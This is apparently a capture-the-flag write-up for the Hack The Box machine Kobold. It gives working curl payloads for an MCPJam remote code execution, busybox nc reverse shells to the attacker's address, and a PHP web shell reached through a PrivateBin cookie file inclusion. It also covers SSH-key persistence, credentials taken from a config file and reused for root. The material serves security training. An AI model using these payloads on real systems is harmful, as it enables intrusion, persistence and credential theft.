---
title: "HTB Kobold Writeup"
description: Virtual host fuzzing reveals that there are two web apps, PrivateBin and MCPJam. There is an RCE vulnerability in the webserver, CVE-2026-23744 allowing us to get a reverse shell as ben user. Ben user does not have much privileges but can write to a certain directory that is mounted in PrivateBin Docker. We can leverage this file write capability and CVE-2025-64714 to get a local file inclusion vulnerability. In the docker container, we enumerate some credentials. In the machine, there is a port that is running Arcane (Sort of like portainer). By using the previously collected credentials, we can log in to the application and obtain a shell as root.
date: 2026-11-30T10:09:10-05:00
image: 1.png
tags:
    - HTB
categories:
    - htb-writeups
comments: false
---

## Preliminary Scan
1. All TCP Port scan
```sh
sudo nmap -Pn 10.129.170.241 -sS -p- --min-rate 20000 -oN nmap/allTcpPortScan.nmap
```
Output:
```
Starting Nmap 7.95 ( https://nmap.org ) at 2026-03-22 21:22 EDT
Warning: 10.129.170.241 giving up on port because retransmission cap hit (10).
Nmap scan report for 10.129.170.241
Host is up (0.11s latency).
Not shown: 65531 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
443/tcp  open  https
3552/tcp open  taserver

Nmap done: 1 IP address (1 host up) scanned in 7.64 seconds
```
2. All UDP port scan
```sh
sudo nmap -Pn 10.129.170.241 -sU -p- --min-rate 20000 -oN nmap/allUdpPortScan.nmap
```
Output:
```
Nmap scan report for 10.129.170.241
Host is up (0.15s latency).
All 65535 scanned ports on 10.129.170.241 are in ignored states.
Not shown: 65492 open|filtered udp ports (no-response), 43 closed udp ports (port-unreach)

Nmap done: 1 IP address (1 host up) scanned in 37.88 seconds
```
3. Script and version scan
```
# Nmap 7.95 scan initiated Sun Mar 22 21:23:20 2026 as: /usr/lib/nmap/nmap -Pn -sCV -p22,80,443,3552 --min-rate 20000 -oN nmap/scriptVersionScan.nmap 10.129.170.241
Nmap scan report for 10.129.170.241
Host is up (0.28s latency).

PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 8c:45:12:36:03:61:de:0f:0b:2b:c3:9b:2a:92:59:a1 (ECDSA)
|_  256 d2:3c:bf:ed:55:4a:52:13:b5:34:d2:fb:8f:e4:93:bd (ED25519)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to https://kobold.htb/
443/tcp  open  ssl/http nginx 1.24.0 (Ubuntu)
| tls-alpn: 
|   http/1.1
|   http/1.0
|_  http/0.9
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=kobold.htb
| Subject Alternative Name: DNS:kobold.htb, DNS:*.kobold.htb
| Not valid before: 2026-03-15T15:08:55
|_Not valid after:  2125-02-19T15:08:55
|_http-title: Did not follow redirect to https://kobold.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
3552/tcp open  http     Golang net/http server
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
| fingerprint-strings: 
|   GenericLines: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest: 
|     HTTP/1.0 200 OK
|     Accept-Ranges: bytes
|     Cache-Control: no-cache, no-store, must-revalidate
|     Content-Length: 2081
|     Content-Type: text/html; charset=utf-8
|     Expires: 0
|     Pragma: no-cache
|     Date: Mon, 23 Mar 2026 01:27:17 GMT
|     <!doctype html>
|     <html lang="%lang%">
|     <head>
|     <meta charset="utf-8" />
|     <meta http-equiv="Cache-Control" content="no-cache, no-store, must-revalidate" />
|     <meta http-equiv="Pragma" content="no-cache" />
|     <meta http-equiv="Expires" content="0" />
|     <link rel="icon" href="/api/app-images/favicon" />
|     <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, viewport-fit=cover" />
|     <link rel="manifest" href="/app.webmanifest" />
|     <meta name="theme-color" content="oklch(1 0 0)" media="(prefers-color-scheme: light)" />
|     <meta name="theme-color" content="oklch(0.141 0.005 285.823)" media="(prefers-color-scheme: dark)" />
|     <link rel="modu
|   HTTPOptions: 
|     HTTP/1.0 200 OK
|     Accept-Ranges: bytes
|     Cache-Control: no-cache, no-store, must-revalidate
|     Content-Length: 2081
|     Content-Type: text/html; charset=utf-8
|     Expires: 0
|     Pragma: no-cache
|     Date: Mon, 23 Mar 2026 01:27:18 GMT
|     <!doctype html>
|     <html lang="%lang%">
|     <head>
|     <meta charset="utf-8" />
|     <meta http-equiv="Cache-Control" content="no-cache, no-store, must-revalidate" />
|     <meta http-equiv="Pragma" content="no-cache" />
|     <meta http-equiv="Expires" content="0" />
|     <link rel="icon" href="/api/app-images/favicon" />
|     <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, viewport-fit=cover" />
|     <link rel="manifest" href="/app.webmanifest" />
|     <meta name="theme-color" content="oklch(1 0 0)" media="(prefers-color-scheme: light)" />
|     <meta name="theme-color" content="oklch(0.141 0.005 285.823)" media="(prefers-color-scheme: dark)" />
|_    <link rel="modu
```
## Web Application Research
1. Perform Virtual Host fuzzing
```sh
ffuf -w /opt/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u https://kobold.htb -H 'Host: FUZZ.kobold.htb' -ic -o fuzzing/kobold.htb_vhost_fuzz.txt -fs 154
```
Output:
```
bin                     [Status: 200, Size: 24402, Words: 1218, Lines: 386, Duration: 177ms]
mcp                     [Status: 200, Size: 466, Words: 57, Lines: 15, Duration: 154ms]
```
2. `bin.kobold.htb` is a [PrivateBin](https://github.com/PrivateBin/PrivateBin/security) application version 2.0.2
![htb-kobold-1.png](htb-kobold-1.png)
3. `mcp.kobold.htb` is a MCPJam server version 1.4.2
![htb-kobold-2.png](htb-kobold-2.png)
4. There is a RCE vulnerability in the mcp webserver- [CVE-2026-23744](https://github.com/MCPJam/inspector/security/advisories/GHSA-232v-j27c-5pp6)
5. To exploit it,
```sh
curl -k https://mcp.kobold.htb/api/mcp/connect --header "Content-Type: application/json" --data "{\"serverConfig\":{\"command\":\"ping\",\"args\":[\"10.10.14.8\"],\"env\":{}},\"serverId\":\"mytest\"}" 
```
On our machine,
```
sudo tcpdump -i tun0 icmp
```
Output:
```
22:08:38.710810 IP kobold.htb > 10.10.14.8: ICMP echo request, id 5328, seq 12, length 64
22:08:38.710841 IP 10.10.14.8 > kobold.htb: ICMP echo reply, id 5328, seq 12, length 64
22:08:39.661207 IP kobold.htb > 10.10.14.8: ICMP echo request, id 5328, seq 13, length 64
22:08:39.661239 IP 10.10.14.8 > kobold.htb: ICMP echo reply, id 5328, seq 13, length 64
```
- Yay
6. To get a reverse shell,
```sh
curl -k https://mcp.kobold.htb/api/mcp/connect --header "Content-Type: application/json" --data "{\"serverConfig\":{\"command\":\"busybox\",\"args\":[\"nc\", \"10.10.14.25\", \"9999\", \"-e\", \"bash\"],\"env\":{}},\"serverId\":\"mytest\"}"
```
On our machine,
```
nc -lvnp 9999
listening on [any] 9999 ...
connect to [10.10.14.8] from (UNKNOWN) [10.129.170.241] 55420
id
uid=1001(ben) gid=1001(ben) groups=1001(ben),37(operator)
```
- Yay
## Shell as ben
1. The shell is unstable. However, we just need to upgrade our TTY shell
```sh
script -qc /bin/bash /dev/null
```
Background the shell. `CTRL+Z`
On your machine,
```sh
stty raw -echo; fg
```
Then, press enter twice
2. Nginx 
```nginx
server {                                                                                                                                    
    listen 443 ssl;
    server_name mcp.kobold.htb;

    ssl_certificate /privatebin-data/certs/cert.pem;
    ssl_certificate_key /privatebin-data/certs/key.pem;

    access_log /var/log/nginx/mcpjam_access.log combined;
    error_log /var/log/nginx/mcpjam_error.log;

    location / {
        proxy_pass http://127.0.0.1:6274;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;
    }
}
server {
    listen 80;
    server_name bin.kobold.htb;
    return 301 https://bin.kobold.htb$request_uri;
}

server {
    listen 443 ssl;
    server_name bin.kobold.htb;

    ssl_certificate /privatebin-data/certs/cert.pem;
    ssl_certificate_key /privatebin-data/certs/key.pem;

    access_log /var/log/nginx/privatebin_access.log combined;
    error_log /var/log/nginx/privatebin_error.log;

    location / {
        proxy_pass http://127.0.0.1:8080;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
        proxy_set_header X-Forwarded-Proto $scheme;
    }
}
```
3. Listening ports
```sh
ss -tlnp
```
Output:
```
State  Recv-Q Send-Q Local Address:Port  Peer Address:PortProcess                         
LISTEN 0      4096       127.0.0.1:8080       0.0.0.0:*                                   
LISTEN 0      4096       127.0.0.1:38831      0.0.0.0:*                                   
LISTEN 0      4096   127.0.0.53%lo:53         0.0.0.0:*                                   
LISTEN 0      511          0.0.0.0:80         0.0.0.0:*                                   
LISTEN 0      4096         0.0.0.0:22         0.0.0.0:*                                   
LISTEN 0      511        127.0.0.1:6274       0.0.0.0:*    users:(("node",pid=1642,fd=33))
LISTEN 0      4096      127.0.0.54:53         0.0.0.0:*                                   
LISTEN 0      511          0.0.0.0:443        0.0.0.0:*                                   
LISTEN 0      4096               *:3552             *:*                                   
LISTEN 0      4096            [::]:22            [::]:*  
```
4. ID
```sh
id
```
Output:
```
uid=1001(ben) gid=1001(ben) groups=1001(ben),37(operator)
```
5. `/etc/passwd`
```sh
cat /etc/passwd | grep -v "nologin\|false"
```
Output:
```
root:x:0:0:root:/root:/bin/bash
sync:x:4:65534:sync:/bin:/bin/sync
ben:x:1001:1001::/home/ben:/bin/bash
alice:x:1002:1002::/home/alice:/bin/bash
```
6. Nothing interesting in ben's user directory. However, I will drop my SSH key here
```
echo "ssh-rsa AA<SNIP>vmw== kali@kali" > authorized_keys
```
7. Interesting file in root
```
ben@kobold:/privatebin-data$ ls -la
total 20
drwxrwx---  5 root operator 4096 Mar 15 21:23 .
drwxr-xr-x 22 root root     4096 Mar 16 20:57 ..
drwxrwx---  2 root operator 4096 Mar 15 21:23 certs
drwxr-x---  2 root       82 4096 Mar 15 21:23 cfg
drwxrwxrwx  6 root operator 4096 Mar 23 01:48 data
```
8. Doesn't seem like much I can do as operator
```
find / -group operator 2>/dev/null 
/privatebin-data
/privatebin-data/certs
/privatebin-data/certs/key.pem
/privatebin-data/certs/cert.pem
/privatebin-data/data
/privatebin-data/data/purge_limiter.php
/privatebin-data/data/bd
/privatebin-data/data/bd/b5
/privatebin-data/data/.htaccess
/privatebin-data/data/e3
/privatebin-data/data/traffic_limiter.php
/privatebin-data/data/salt.php
```
9. Groups the user alice is part of
```
cat /etc/group | grep alice
operator:x:37:ben,alice
docker:x:111:alice
alice:x:1002:
```
10. As I was out of ideas, I just decide to write into `/privatebin-data/data`
```
echo "<?php phpinfo(); ?>" > shell.php
```
We can leverage this [CVE-2025-64714](https://github.com/PrivateBin/PrivateBin/security/advisories/GHSA-g2j9-g8r5-rg82) to get a local file inclusion!
```sh
curl -k --cookie  'template=../data/shell' https://bin.kobold.htb/ -v
```
I guess it is because the directory is being mounted into the docker container. Can consider using [DEEPCE](https://github.com/stealthcopter/deepce) to enumerate vulnerabilities.
11. We can web shell like this:
```SH
echo '<?php echo `$_GET[0]` ?>' > shell3.php
```
On our machine,
```sh
curl -k --cookie  'template=../data/shell3' 'https://bin.kobold.htb/?0=id'
uid=65534(nobody) gid=82(www-data) groups=82(www-data)
```
12. To get a reverse shell,
```sh
curl -k --cookie  'template=../data/shell3' 'https://bin.kobold.htb/?0=busybox+nc+10.10.14.8+9998+-e+sh' 
```
On my machine,
```
nc -lvnp 9998
listening on [any] 9998 ...
connect to [10.10.14.8] from (UNKNOWN) [10.129.170.241] 45059
id
uid=65534(nobody) gid=82(www-data) groups=82(www-data)
```
## Shell as www-data in Docker container
1. Let's see the configuration file
```
cat conf.php | grep -v ';\|^$'
```
Output:
```
<snip>
[purge]
limit = 300
batchsize = 10
[model]
class = Filesystem
[model_options]
dir = PATH "data"
[model]
[model_options]
usr = "privatebin"
pwd = "ComplexP@sswordAdmin1928"
```
On further reading,
```toml
[model]
; example of DB configuration for MySQL
; Temporarily disabling while we migrate to new server for loadbalancing
;class = Database
[model_options]
dsn = "mysql:host=localhost;dbname=privatebin;charset=UTF8"
tbl = "privatebin_"    ; table prefix
usr = "privatebin"
pwd = "ComplexP@sswordAdmin1928"
opt[12] = true   ; PDO::ATTR_PERSISTENT 
```
## Back to Shell as ben
1. I see this listening port on kobold
```
ss -tlnp
State  Recv-Q  Send-Q   Local Address:Port    Peer Address:Port Process                                                         
LISTEN 0       4096        127.0.0.54:53           0.0.0.0:*                                                                    
LISTEN 0       4096           0.0.0.0:22           0.0.0.0:*                                                                    
LISTEN 0       511            0.0.0.0:80           0.0.0.0:*                                                                    
LISTEN 0       511          127.0.0.1:6274         0.0.0.0:*     users:(("node",pid=1639,fd=32))                                
LISTEN 0       511            0.0.0.0:443          0.0.0.0:*                                                                    
LISTEN 0       4096     127.0.0.53%lo:53           0.0.0.0:*                                                                    
LISTEN 0       4096         127.0.0.1:8080         0.0.0.0:*                                                                    
LISTEN 0       4096         127.0.0.1:36687        0.0.0.0:*                                                                    
LISTEN 0       4096              [::]:22              [::]:*                                                                    
LISTEN 0       4096                 *:3552               *:*  
```
To forward this port to our host,
```
ssh -L 3552:localhost:3552 ben@kobold.htb
```
2. It is running an instance of Arcane version 1.13.0
![htb-kobold-3.png](htb-kobold-3.png)
It is vulnerable to [CVE-2026-23944](https://github.com/getarcaneapp/arcane/security/advisories/GHSA-2jv8-39rp-cqqr) 
3. A bit guessy but from the documentation, the default username and password is `arcane:arcane-admin`
4. However, the password is `arcane:ComplexP@sswordAdmin1928`
5. Let's mount the `/root` directory in a new container like this.
![htb-kobold-4.png](htb-kobold-4.png)
![htb-kobold-5.png](htb-kobold-5.png)
To access the terminal, press inspect and go to Shell
![htb-kobold-6.png](htb-kobold-6.png)
![htb-kobold-7.png](htb-kobold-7.png)
- We are root!